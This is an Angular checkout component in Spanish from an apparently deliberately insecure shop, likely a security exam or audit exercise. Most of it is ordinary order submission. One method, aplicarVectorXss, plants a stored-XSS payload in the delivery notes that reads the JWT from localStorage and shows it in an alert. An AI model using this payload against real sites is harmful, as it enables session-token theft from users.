import { Component } from '@angular/core';
import { CommonModule } from '@angular/common';
import { FormsModule } from '@angular/forms';
import { Router, RouterModule } from '@angular/router';
import { TiendaService } from '../../services/tienda.service';
import { AuthService } from '../../services/auth.service';
import { ItemPedido } from '../../models/orden.model';

@Component({
  selector: 'app-checkout',
  standalone: true,
  imports: [CommonModule, FormsModule, RouterModule],
  templateUrl: './checkout.component.html'
})
export class CheckoutComponent {
  direccionEntrega = 'Av. Central 123, San José, Costa Rica';
  notasEntrega = 'Dejar paquete en recepción si no respondo el timbre.';
  cargando = false;
  errorMsg = '';

  constructor(
    public tiendaService: TiendaService,
    public authService: AuthService,
    private router: Router
  ) {}

  aplicarVectorXss(): void {
    this.notasEntrega = '<img src="x" onerror="alert(\'AUDITORIA FORENSE EXAMEN II: Brecha XSS Persistente Confirmada! Token JWT: \' + localStorage.getItem(\'insecure_shop_token\'))">';
  }

  procesarOrden(): void {
    const user = this.authService.currentUser();
    if (!user) {
      this.errorMsg = 'Debe iniciar sesión para registrar una orden de compra.';
      return;
    }

    const itemsCarrito = this.tiendaService.carrito();
    if (itemsCarrito.length === 0) {
      this.errorMsg = 'El carrito de compras está vacío.';
      return;
    }

    if (!this.direccionEntrega.trim()) {
      this.errorMsg = 'La dirección de entrega es obligatoria.';
      return;
    }

    this.cargando = true;
    this.errorMsg = '';

    const itemsPedido: ItemPedido[] = itemsCarrito.map(i => ({
      productoId: i.producto.id,
      cantidad: i.cantidad
    }));

    this.tiendaService.crearOrden({
      usuarioId: user.usuarioId,
      direccionEntrega: this.direccionEntrega,
      notasEntrega: this.notasEntrega,
      items: itemsPedido
    }).subscribe({
      next: (ordenCreada) => {
        this.cargando = false;
        this.tiendaService.limpiarCarrito();
        this.router.navigate(['/ordenes', ordenCreada.id]);
      },
      error: (err) => {
        this.cargando = false;
        this.errorMsg = err.error?.message || err.error?.detail || 'Error al procesar la orden en el servidor.';
      }
    });
  }
}
